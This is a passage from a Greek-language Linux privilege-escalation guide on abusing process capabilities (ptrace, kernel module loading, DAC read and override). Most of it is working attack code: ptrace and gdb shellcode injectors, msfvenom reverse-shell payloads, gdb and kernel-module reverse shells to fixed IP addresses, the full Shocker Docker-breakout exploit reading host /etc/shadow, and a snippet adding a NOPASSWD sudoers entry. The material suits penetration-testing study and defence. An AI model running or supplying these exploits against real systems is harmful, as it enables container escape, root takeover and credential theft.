# https://code.woboq.org/qt5/include/sys/user.h.html#user_regs_struct
class user_regs_struct(ctypes.Structure):
    _fields_ = [
        ("r15", ctypes.c_ulonglong),
        ("r14", ctypes.c_ulonglong),
        ("r13", ctypes.c_ulonglong),
        ("r12", ctypes.c_ulonglong),
        ("rbp", ctypes.c_ulonglong),
        ("rbx", ctypes.c_ulonglong),
        ("r11", ctypes.c_ulonglong),
        ("r10", ctypes.c_ulonglong),
        ("r9", ctypes.c_ulonglong),
        ("r8", ctypes.c_ulonglong),
        ("rax", ctypes.c_ulonglong),
        ("rcx", ctypes.c_ulonglong),
        ("rdx", ctypes.c_ulonglong),
        ("rsi", ctypes.c_ulonglong),
        ("rdi", ctypes.c_ulonglong),
        ("orig_rax", ctypes.c_ulonglong),
        ("rip", ctypes.c_ulonglong),
        ("cs", ctypes.c_ulonglong),
        ("eflags", ctypes.c_ulonglong),
        ("rsp", ctypes.c_ulonglong),
        ("ss", ctypes.c_ulonglong),
        ("fs_base", ctypes.c_ulonglong),
        ("gs_base", ctypes.c_ulonglong),
        ("ds", ctypes.c_ulonglong),
        ("es", ctypes.c_ulonglong),
        ("fs", ctypes.c_ulonglong),
        ("gs", ctypes.c_ulonglong),
    ]

libc = ctypes.CDLL("libc.so.6")

pid=int(sys.argv[1])

# Define argument type and respone type.
libc.ptrace.argtypes = [ctypes.c_uint64, ctypes.c_uint64, ctypes.c_void_p, ctypes.c_void_p]
libc.ptrace.restype = ctypes.c_uint64

# Attach to the process
libc.ptrace(PTRACE_ATTACH, pid, None, None)
registers=user_regs_struct()

# Retrieve the value stored in registers
libc.ptrace(PTRACE_GETREGS, pid, None, ctypes.byref(registers))
print("Instruction Pointer: " + hex(registers.rip))
print("Injecting Shellcode at: " + hex(registers.rip))

# Shell code copied from exploit db. https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c
shellcode = "\x48\x31\xc0\x48\x31\xd2\x48\x31\xf6\xff\xc6\x6a\x29\x58\x6a\x02\x5f\x0f\x05\x48\x97\x6a\x02\x66\xc7\x44\x24\x02\x15\xe0\x54\x5e\x52\x6a\x31\x58\x6a\x10\x5a\x0f\x05\x5e\x6a\x32\x58\x0f\x05\x6a\x2b\x58\x0f\x05\x48\x97\x6a\x03\x5e\xff\xce\xb0\x21\x0f\x05\x75\xf8\xf7\xe6\x52\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53\x48\x8d\x3c\x24\xb0\x3b\x0f\x05"

# Inject the shellcode into the running process byte by byte.
for i in xrange(0,len(shellcode),4):
    # Convert the byte to little endian.
    shellcode_byte_int=int(shellcode[i:4+i].encode('hex'),16)
    shellcode_byte_little_endian=struct.pack("<I", shellcode_byte_int).rstrip('\x00').encode('hex')
    shellcode_byte=int(shellcode_byte_little_endian,16)

    # Inject the byte.
    libc.ptrace(PTRACE_POKETEXT, pid, ctypes.c_void_p(registers.rip+i),shellcode_byte)

print("Shellcode Injected!!")

# Modify the instuction pointer
registers.rip=registers.rip+2

# Set the registers
libc.ptrace(PTRACE_SETREGS, pid, None, ctypes.byref(registers))
print("Final Instruction Pointer: " + hex(registers.rip))

# Detach from the process.
libc.ptrace(PTRACE_DETACH, pid, None, None)
```

**Παράδειγμα με δυαδικό αρχείο (gdb)**

`gdb` με δυνατότητα `ptrace`:

```
/usr/bin/gdb = cap_sys_ptrace+ep
```

Μια δυνατότητα σε ένα πρόγραμμα αποσφαλμάτωσης αποτελεί μόνο ένδειξη για περαιτέρω έλεγχο. Εξετάστε αν η τρέχουσα διεργασία μπορεί να εκτελέσει το συγκεκριμένο αρχείο (συμπεριλαμβανομένων των δικαιωμάτων ομάδας και ACL), αν η `CAP_SYS_PTRACE` είναι ενεργή μετά την εκτέλεση, και αν μια διεργασία-στόχος με υψηλότερα δικαιώματα είναι ορατή και μπορεί να προσαρτηθεί στον ίδιο χώρο ονομάτων PID. Τα `no_new_privs`, μια προσάρτηση `nosuid`, το σύνολο ορίων δυνατοτήτων, το Yama, το seccomp ή ένα LSM μπορούν να αλλάξουν το αποτέλεσμα. Ανατρέξτε στο [`capabilities(7)`](https://man7.org/linux/man-pages/man7/capabilities.7.html) και στην [τεκμηρίωση του πυρήνα για το Yama](https://docs.kernel.org/admin-guide/LSM/Yama.html). Καταγράψτε μεταδεδομένα αρχείων και διεργασιών χωρίς να προσαρτηθείτε σε διεργασία-στόχο.

Δημιουργήστε shellcode με το msfvenom για εισαγωγή στη μνήμη μέσω gdb

```python
# msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.11 LPORT=9001 -f py -o revshell.py
buf =  b""
buf += b"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05"
buf += b"\x48\x97\x48\xb9\x02\x00\x23\x29\x0a\x0a\x0e\x0b"
buf += b"\x51\x48\x89\xe6\x6a\x10\x5a\x6a\x2a\x58\x0f\x05"
buf += b"\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75"
buf += b"\xf6\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69\x6e\x2f"
buf += b"\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48\x89\xe6"
buf += b"\x0f\x05"

# Divisible by 8
payload = b"\x90" * (-len(buf) % 8) + buf

# Change endianess and print gdb lines to load the shellcode in RIP directly
for i in range(0, len(buf), 8):
	chunk = payload[i:i+8][::-1]
	chunks = "0x"
	for byte in chunk:
		chunks += f"{byte:02x}"

	print(f"set {{long}}($rip+{i}) = {chunks}")
```

Κάντε αποσφαλμάτωση μιας διεργασίας root με το gdb και αντιγράψτε και επικολλήστε τις γραμμές gdb που δημιουργήθηκαν προηγουμένως:

```bash
# Let's write the commands to a file
echo 'set {long}($rip+0) = 0x296a909090909090
set {long}($rip+8) = 0x5e016a5f026a9958
set {long}($rip+16) = 0x0002b9489748050f
set {long}($rip+24) = 0x48510b0e0a0a2923
set {long}($rip+32) = 0x582a6a5a106ae689
set {long}($rip+40) = 0xceff485e036a050f
set {long}($rip+48) = 0x6af675050f58216a
set {long}($rip+56) = 0x69622fbb4899583b
set {long}($rip+64) = 0x8948530068732f6e
set {long}($rip+72) = 0x050fe689485752e7
c' > commands.gdb
# In this case there was a sleep run by root
## NOTE that the process you abuse will die after the shellcode
/usr/bin/gdb -p $(pgrep sleep)
[...]
(gdb) source commands.gdb
Continuing.
process 207009 is executing new program: /usr/bin/dash
[...]
```

**Παράδειγμα με περιβάλλον (διαφυγή από Docker) - Μια ακόμη κατάχρηση του gdb**

Αν είναι εγκατεστημένο το **GDB** (ή μπορείτε να το εγκαταστήσετε, για παράδειγμα, με `apk add gdb` ή `apt install gdb`), μπορείτε να **κάνετε αποσφαλμάτωση μιας ορατής διεργασίας του κεντρικού υπολογιστή** και να την κάνετε να καλέσει τη συνάρτηση `system`. Αυτό απαιτεί ενεργή `CAP_SYS_PTRACE` στον χώρο ονομάτων χρήστη της διεργασίας-στόχου και ορατότητα στον χώρο ονομάτων PID του κεντρικού υπολογιστή· **δεν** απαιτεί `CAP_SYS_ADMIN`. Το Yama, η κατάσταση μη απορρίψιμης διεργασίας, το seccomp και η πολιτική LSM εξακολουθούν να μπορούν να εμποδίσουν την προσάρτηση.

```bash
gdb -p 1234
(gdb) call (void)system("ls")
(gdb) call (void)system("sleep 5")
(gdb) call (void)system("bash -c 'bash -i >& /dev/tcp/192.168.115.135/5656 0>&1'")
```

Δεν θα μπορείτε να δείτε την έξοδο της εντολής που εκτελέστηκε, αλλά η εντολή θα εκτελεστεί από εκείνη τη διεργασία (οπότε αποκτήστε ένα αντίστροφο κέλυφος).

> [!WARNING]
> Αν εμφανιστεί το σφάλμα «Δεν υπάρχει σύμβολο "system" στο τρέχον περιβάλλον», ελέγξτε το προηγούμενο παράδειγμα φόρτωσης shellcode σε πρόγραμμα μέσω του gdb.

**Παράδειγμα με περιβάλλον (διαφυγή από Docker) - Εισαγωγή shellcode**

Μπορείτε να ελέγξετε τις ενεργοποιημένες δυνατότητες μέσα στο κοντέινερ Docker χρησιμοποιώντας:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root
```

Λίστα των **διεργασιών** που εκτελούνται στον **κεντρικό υπολογιστή** `ps -eaf`

1. Λήψη της **αρχιτεκτονικής** `uname -m`
2. Βρείτε ένα **shellcode** για την αρχιτεκτονική ([https://www.exploit-db.com/exploits/41128](https://www.exploit-db.com/exploits/41128))
3. Βρείτε ένα **πρόγραμμα** για να **εισαγάγετε** το **shellcode** στη μνήμη μιας διεργασίας ([https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c](https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c))
4. **Τροποποιήστε** το **shellcode** μέσα στο πρόγραμμα και **μεταγλωττίστε** το `gcc inject.c -o inject`
5. **Εισαγάγετέ** το και αποκτήστε πρόσβαση στο **κέλυφός** σας: `./inject 299; nc 172.17.0.1 5600`

## CAP_SYS_MODULE

Η **[`CAP_SYS_MODULE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** παρέχει σε μια διεργασία τη δυνατότητα να **φορτώνει και να αφαιρεί λειτουργικές μονάδες του πυρήνα (`init_module(2)`, `finit_module(2)` και κλήσεις συστήματος `delete_module(2)`)**, προσφέροντας άμεση πρόσβαση στις βασικές λειτουργίες του πυρήνα. Αυτή η δυνατότητα ενέχει σοβαρούς κινδύνους ασφαλείας, επειδή η φόρτωση μιας λειτουργικής μονάδας μπορεί να τροποποιήσει τη συμπεριφορά του πυρήνα και ενδέχεται να παρακάμψει τα όρια απομόνωσης.<sup>[[6]](#references)[[14]](#references)</sup>
Σε ένα συνηθισμένο κοντέινερ Linux με δικαιώματα root, αυτό στοχεύει τον **κοινόχρηστο πυρήνα του κεντρικού υπολογιστή** και συνεπώς οδηγεί απευθείας σε διαφυγή. Η δυνατότητα πρέπει να είναι ενεργή στον αρχικό χώρο ονομάτων χρήστη, καθώς η φόρτωση λειτουργικών μονάδων δεν περιορίζεται σε χώρο ονομάτων. Ένα περιβάλλον εκτέλεσης με πυρήνα σε επίπεδο χώρου χρήστη ή απομόνωση μέσω εικονικής μηχανής, όπως τα gVisor, Kata ή Hyper-V, αλλάζει το όριο πυρήνα στο οποίο είναι δυνατή η πρόσβαση. Η φόρτωση λειτουργικών μονάδων μπορεί και πάλι να αποκλειστεί από το `modules_disabled`, το κλείδωμα του πυρήνα, την επιβολή υπογραφών, το seccomp ή ένα LSM.<sup>[[14]](#references)</sup>

**Παράδειγμα με δυαδικό αρχείο**

Στο ακόλουθο παράδειγμα, το δυαδικό αρχείο **`python`** διαθέτει αυτήν τη δυνατότητα.

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_module+ep
```

Από προεπιλογή, η εντολή **`modprobe`** αναζητά αρχεία λίστας εξαρτήσεων και αντιστοίχισης στον κατάλογο **`/lib/modules/$(uname -r)`**.\
Για να το εκμεταλλευτούμε αυτό, ας δημιουργήσουμε έναν πλαστό φάκελο **lib/modules** :

```bash
mkdir lib/modules -p
cp -a /lib/modules/5.0.0-20-generic/ lib/modules/$(uname -r)
```

Στη συνέχεια, **μεταγλωττίστε τη λειτουργική μονάδα του πυρήνα —παρακάτω θα βρείτε 2 παραδείγματα— και αντιγράψτε** την σε αυτόν τον φάκελο:

```bash
cp reverse-shell.ko lib/modules/$(uname -r)/
```

Τέλος, εκτελέστε τον απαραίτητο κώδικα Python για να φορτώσετε αυτήν τη λειτουργική μονάδα του πυρήνα:

```python
import kmod
km = kmod.Kmod()
km.set_mod_dir("/path/to/fake/lib/modules/5.0.0-20-generic/")
km.modprobe("reverse-shell")
```

**Παράδειγμα 2 με δυαδικό αρχείο**

Στο ακόλουθο παράδειγμα, το δυαδικό αρχείο **`kmod`** διαθέτει αυτήν τη δυνατότητα.

```bash
getcap -r / 2>/dev/null
/bin/kmod = cap_sys_module+ep
```

Πράγμα που σημαίνει ότι είναι δυνατό να χρησιμοποιήσετε την εντολή **`insmod`** για να φορτώσετε μια μονάδα πυρήνα. Ακολουθήστε το παρακάτω παράδειγμα για να αποκτήσετε ένα **reverse shell** εκμεταλλευόμενοι αυτό το προνόμιο.

**Παράδειγμα με περιβάλλον (διαφυγή από Docker)**

Μπορείτε να ελέγξετε τις ενεργοποιημένες δυνατότητες μέσα στο κοντέινερ Docker χρησιμοποιώντας:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Στην παραπάνω έξοδο μπορείτε να δείτε ότι η δυνατότητα **SYS_MODULE** είναι ενεργοποιημένη.<sup>[[14]](#references)</sup>

**Δημιουργήστε** τη **μονάδα πυρήνα** που θα εκτελέσει ένα reverse shell και το **Makefile** για να τη **μεταγλωττίσετε** :

```c:reverse-shell.c
#include <linux/kmod.h>
#include <linux/module.h>
MODULE_LICENSE("GPL");
MODULE_AUTHOR("AttackDefense");
MODULE_DESCRIPTION("LKM reverse shell module");
MODULE_VERSION("1.0");

char* argv[] = {"/bin/bash","-c","bash -i >& /dev/tcp/10.10.14.8/4444 0>&1", NULL};
static char* envp[] = {"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", NULL };

// call_usermodehelper function is used to create user mode processes from kernel space
static int __init reverse_shell_init(void) {
    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
}

static void __exit reverse_shell_exit(void) {
    printk(KERN_INFO "Exiting\n");
}

module_init(reverse_shell_init);
module_exit(reverse_shell_exit);
```

```bash:Makefile
obj-m +=reverse-shell.o

all:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

> [!WARNING]
> Ο κενός χαρακτήρας πριν από κάθε λέξη εντολής στο Makefile **πρέπει να είναι tab και όχι κενά**!

Εκτελέστε το `make` για να το μεταγλωττίσετε.

```bash
Make[1]: *** /lib/modules/5.10.0-kali7-amd64/build: No such file or directory.  Stop.

sudo apt update
sudo apt full-upgrade
```

Τέλος, εκκινήστε το `nc` μέσα σε ένα κέλυφος και **φορτώστε τη μονάδα** από ένα άλλο· έτσι θα λάβετε το κέλυφος στη διεργασία nc:

```bash
#Shell 1
nc -lvnp 4444

#Shell 2
insmod reverse-shell.ko #Launch the reverse shell
```

**Ο κώδικας αυτής της τεχνικής αντιγράφηκε από το εργαστήριο «Κατάχρηση της δυνατότητας SYS_MODULE» από** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

Ένα ακόμη παράδειγμα αυτής της τεχνικής βρίσκεται στο [https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host](https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host)

## CAP_DAC_READ_SEARCH

Η [**CAP_DAC_READ_SEARCH**](https://man7.org/linux/man-pages/man7/capabilities.7.html) επιτρέπει σε μια διεργασία να **παρακάμπτει τα δικαιώματα ανάγνωσης αρχείων και τα δικαιώματα ανάγνωσης και εκτέλεσης καταλόγων**. Επιτρέπει επίσης τη χρήση της `open_by_handle_at(2)`, η οποία ερμηνεύει ένα έγκυρο file handle σε σχέση με έναν περιγραφέα αρχείου προσάρτησης για το ίδιο προσαρτημένο σύστημα αρχείων. Δεν εκθέτει αυτόματα κάθε αρχείο έξω από τον χώρο ονομάτων προσαρτήσεων της διεργασίας. Για διαφυγή μέσω file handle απαιτούνται επιπλέον μια αναφορά σε σύστημα αρχείων σχετική με τον κεντρικό υπολογιστή, έγκυρα ή ανιχνεύσιμα handles, συμβατό σύστημα αρχείων και διάταξη αποθήκευσης, καθώς και να μην υπάρχει αποκλεισμός από το περιβάλλον εκτέλεσης ή το LSM. Η ιστορική τεχνική «Shocker» του Docker επέδειξε έναν τέτοιο συνδυασμό σε ευάλωτες διατάξεις, όπως αναλύεται [εδώ](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3).<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>
**Αυτό σημαίνει ότι μπορείτε να παρακάμψετε τους ελέγχους δικαιωμάτων ανάγνωσης αρχείων και τους ελέγχους δικαιωμάτων ανάγνωσης/εκτέλεσης καταλόγων**.<sup>[[14]](#references)</sup>

Για ένα **προσαρμοσμένο εκτελέσιμο** που διαθέτει αυτή τη δυνατότητα, εξετάστε τι διαβάζει και τι επιστρέφει στον καλούντα. Ένα βοηθητικό πρόγραμμα σάρωσης αρχείων που δέχεται μια διαδρομή προστατευμένου αρχείου και ένα μήκος προθέματος, καθορισμένα από τον καλούντα, και κατόπιν αποκαλύπτει έναν πλήρη κατακερματισμό αυτού του προθέματος, μπορεί να λειτουργήσει ως μαντείο ανάγνωσης αρχείων: αφού ανακτήσετε τα πρώτα `n-1` byte, συγκρίνετε τους κατακερματισμούς των υποψήφιων τιμών για κάθε πιθανό επόμενο byte με τον κατακερματισμό που δίνει το βοηθητικό πρόγραμμα για μήκος `n`. Αυτό δεν εξαρτάται από την εύρεση κρυπτογραφικής σύγκρουσης ούτε ειδικά από το MD5· βασίζεται σε επαναλαμβανόμενα ερωτήματα με επιλεγμένο μήκος και σε ορατούς, ντετερμινιστικούς κατακερματισμούς. Ένας κατακερματισμός ολόκληρου του αρχείου χωρίς έλεγχο του προθέματος δεν τεκμηριώνει την ίδια δυνατότητα. Επιβεβαιώστε ότι ο καλών μπορεί να εκτελέσει το βοηθητικό πρόγραμμα, ότι η δυνατότητα αρχείου του καθίσταται ενεργή, ότι η επιλεγμένη διαδρομή είναι προσβάσιμη στον χώρο ονομάτων προσαρτήσεών του και ότι η περιγραφόμενη συμπεριφορά εισόδου/εξόδου πράγματι υπάρχει. Μην εκτελείτε άγνωστα προνομιούχα βοηθητικά προγράμματα απλώς για να το δοκιμάσετε κατά την παθητική απαρίθμηση.

**Παράδειγμα με δυαδικό αρχείο**

Το δυαδικό αρχείο μπορεί να διαβάζει αρχεία στα οποία έχει πρόσβαση στους χώρους ονομάτων του. Επομένως, αν ένα αρχείο όπως το `tar` διαθέτει αυτήν τη δυνατότητα, μπορεί να διαβάσει το αρχείο shadow:

```bash
cd /etc
tar -czf /tmp/shadow.tar.gz shadow #Compress show file in /tmp
cd /tmp
tar -cxf shadow.tar.gz
```

**Παράδειγμα με το δυαδικό αρχείο 2**

Σε αυτήν την περίπτωση, ας υποθέσουμε ότι το δυαδικό αρχείο **`python`** διαθέτει αυτήν τη δυνατότητα. Για να εμφανίσετε τα αρχεία του root, μπορείτε να εκτελέσετε:

```python
import os
for r, d, f in os.walk('/root'):
    for filename in f:
        print(filename)
```

Και για να διαβάσετε ένα αρχείο, μπορείτε να εκτελέσετε:

```python
print(open("/etc/shadow", "r").read())
```

**Παράδειγμα σε περιβάλλον (διαφυγή από Docker)**

Μπορείτε να ελέγξετε τις ενεργοποιημένες δυνατότητες μέσα στο κοντέινερ Docker χρησιμοποιώντας την εντολή `capsh --print`.<sup>[[14]](#references)[[26]](#references)</sup>

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Στην προηγούμενη έξοδο μπορείτε να δείτε ότι η δυνατότητα **DAC_READ_SEARCH** είναι ενεργοποιημένη. Παρακάμπτει τους ελέγχους DAC για ανάγνωση και αναζήτηση και επιτρέπει την κλήση `open_by_handle_at(2)`· δεν αποτελεί από μόνη της δυνατότητα αποσφαλμάτωσης διεργασιών.<sup>[[14]](#references)</sup>

Μπορείτε να μάθετε πώς λειτουργεί το παρακάτω exploit στο [https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3), αλλά, με λίγα λόγια, Η δυνατότητα **CAP_DAC_READ_SEARCH** επιτρέπει την περιήγηση στο σύστημα αρχείων χωρίς ελέγχους δικαιωμάτων και την κλήση `open_by_handle_at(2)`· έτσι μπορεί να εκθέσει αρχεία που έχουν ανοίξει άλλες διεργασίες, όταν είναι προσβάσιμα οι σχετικοί χώροι ονομάτων και τα προσαρτημένα συστήματα αρχείων.<sup>[[13]](#references)[[14]](#references)</sup>

Το αρχικό exploit που καταχράται αυτά τα δικαιώματα για να διαβάζει αρχεία από τον κεντρικό υπολογιστή βρίσκεται εδώ: [http://stealth.openwall.net/xSports/shocker.c](http://stealth.openwall.net/xSports/shocker.c)· η παρακάτω είναι μια **τροποποιημένη έκδοση, στην οποία μπορείτε να δώσετε ως πρώτο όρισμα το αρχείο προς ανάγνωση και να αποθηκεύσετε το αποτέλεσμά του σε αρχείο**.<sup>[[12]](#references)</sup>

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker.c -o shocker
// ./socker /etc/shadow shadow #Read /etc/shadow from host and save result in shadow file in current dir

struct my_file_handle {
    unsigned int handle_bytes;
    int handle_type;
    unsigned char f_handle[8];
};

void die(const char *msg)
{
    perror(msg);
    exit(errno);
}

void dump_handle(const struct my_file_handle *h)
{
    fprintf(stderr,"[*] #=%d, %d, char nh[] = {", h->handle_bytes,
    h->handle_type);
    for (int i = 0; i < h->handle_bytes; ++i) {
        fprintf(stderr,"0x%02x", h->f_handle[i]);
        if ((i + 1) % 20 == 0)
        fprintf(stderr,"\n");
        if (i < h->handle_bytes - 1)
        fprintf(stderr,", ");
    }
    fprintf(stderr,"};\n");
}

int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle
*oh)
{
    int fd;
    uint32_t ino = 0;
    struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
    };
    DIR *dir = NULL;
    struct dirent *de = NULL;
    path = strchr(path, '/');
    // recursion stops if path has been resolved
    if (!path) {
        memcpy(oh->f_handle, ih->f_handle, sizeof(oh->f_handle));
        oh->handle_type = 1;
        oh->handle_bytes = 8;
        return 1;
    }

    ++path;
    fprintf(stderr, "[*] Resolving '%s'\n", path);
    if ((fd = open_by_handle_at(bfd, (struct file_handle *)ih, O_RDONLY)) < 0)
        die("[-] open_by_handle_at");
    if ((dir = fdopendir(fd)) == NULL)
        die("[-] fdopendir");
    for (;;) {
        de = readdir(dir);
        if (!de)
        break;
        fprintf(stderr, "[*] Found %s\n", de->d_name);
        if (strncmp(de->d_name, path, strlen(de->d_name)) == 0) {
            fprintf(stderr, "[+] Match: %s ino=%d\n", de->d_name, (int)de->d_ino);
            ino = de->d_ino;
            break;
        }
    }

    fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
    if (de) {
        for (uint32_t i = 0; i < 0xffffffff; ++i) {
            outh.handle_bytes = 8;
            outh.handle_type = 1;
            memcpy(outh.f_handle, &ino, sizeof(ino));
            memcpy(outh.f_handle + 4, &i, sizeof(i));
            if ((i % (1<<20)) == 0)
                fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de->d_name, i);
            if (open_by_handle_at(bfd, (struct file_handle *)&outh, 0) > 0) {
                closedir(dir);
                close(fd);
                dump_handle(&outh);
                return find_handle(bfd, path, &outh, oh);
            }
        }
    }
    closedir(dir);
    close(fd);
    return 0;
}


int main(int argc,char* argv[] )
{
    char buf[0x1000];
    int fd1, fd2;
    struct my_file_handle h;
    struct my_file_handle root_h = {
        .handle_bytes = 8,
        .handle_type = 1,
        .f_handle = {0x02, 0, 0, 0, 0, 0, 0, 0}
    };

    fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");

    read(0, buf, 1);

    // get a FS reference from something mounted in from outside
    if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
        die("[-] open");

    if (find_handle(fd1, argv[1], &root_h, &h) <= 0)
        die("[-] Cannot find valid handle!");

    fprintf(stderr, "[!] Got a final handle!\n");
    dump_handle(&h);

    if ((fd2 = open_by_handle_at(fd1, (struct file_handle *)&h, O_RDONLY)) < 0)
        die("[-] open_by_handle");

    memset(buf, 0, sizeof(buf));
    if (read(fd2, buf, sizeof(buf) - 1) < 0)
        die("[-] read");

    printf("Success!!\n");

    FILE *fptr;
    fptr = fopen(argv[2], "w");
    fprintf(fptr,"%s", buf);
    fclose(fptr);

    close(fd2); close(fd1);

    return 0;
}
```

> [!WARNING]
> Το exploit πρέπει να εντοπίσει έναν δείκτη προς κάτι που είναι προσαρτημένο στον κεντρικό υπολογιστή. Το αρχικό exploit χρησιμοποιούσε το αρχείο /.dockerinit, ενώ αυτή η τροποποιημένη έκδοση χρησιμοποιεί το /etc/hostname. Αν το exploit δεν λειτουργεί, ίσως χρειάζεται να ορίσετε διαφορετικό αρχείο. Για να βρείτε ένα αρχείο που είναι προσαρτημένο στον κεντρικό υπολογιστή, απλώς εκτελέστε την εντολή mount:

![CAP SYS MODULE - CAP DAC READ SEARCH: Το exploit πρέπει να εντοπίσει έναν δείκτη προς κάτι που είναι προσαρτημένο στον κεντρικό υπολογιστή. Το αρχικό exploit χρησιμοποιούσε το αρχείο /.dockerinit και αυτή η τροποποιημένη έκδοση χρησιμοποιεί...](<../../images/image (407) (1).png>)

**Ο κώδικας αυτής της τεχνικής αντιγράφηκε από το εργαστήριο «Abusing DAC_READ_SEARCH Capability» του** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>


## CAP_DAC_OVERRIDE

**Αυτή η δυνατότητα παρακάμπτει τους ελέγχους δικαιωμάτων ανάγνωσης και εγγραφής αρχείων και τους περισσότερους ελέγχους εκτέλεσης**· για να εκτελεστεί ένα συνηθισμένο αρχείο, εξακολουθεί να απαιτείται ορισμένο τουλάχιστον ένα bit εκτέλεσης. Δεν παρακάμπτει ένα προσαρτημένο σύστημα αρχείων μόνο για ανάγνωση, την κατάσταση αμεταβλητότητας ή την άρνηση από LSM.<sup>[[14]](#references)</sup>

Αναζητήστε αρχεία που γίνονται αναγνώσιμα ή εγγράψιμα λόγω συμμετοχής σε προνομιούχα ομάδα· οι χρήσιμοι στόχοι εξαρτώνται από τον κάτοχο και τα bit λειτουργιών του αρχείου στον στόχο.<sup>[[14]](#references)</sup>

**Παράδειγμα με δυαδικό αρχείο**

Σε αυτό το παράδειγμα, το vim διαθέτει αυτήν τη δυνατότητα, επομένως μπορείτε να τροποποιήσετε οποιοδήποτε αρχείο, όπως τα _passwd_, _sudoers_ ή _shadow_:

```bash
getcap -r / 2>/dev/null
/usr/bin/vim = cap_dac_override+ep

vim /etc/sudoers #To overwrite it
```

**Παράδειγμα με δυαδικό αρχείο 2**

Σε αυτό το παράδειγμα, το δυαδικό αρχείο **`python`** διαθέτει αυτήν τη δυνατότητα. Μπορείτε να χρησιμοποιήσετε το Python για να παρακάμψετε τους περιορισμούς σε οποιοδήποτε αρχείο:

```python
file=open("/etc/sudoers","a")
file.write("yourusername ALL=(ALL) NOPASSWD:ALL")
file.close()
```

**Παράδειγμα με περιβάλλον + CAP_DAC_READ_SEARCH (διαφυγή από Docker)**

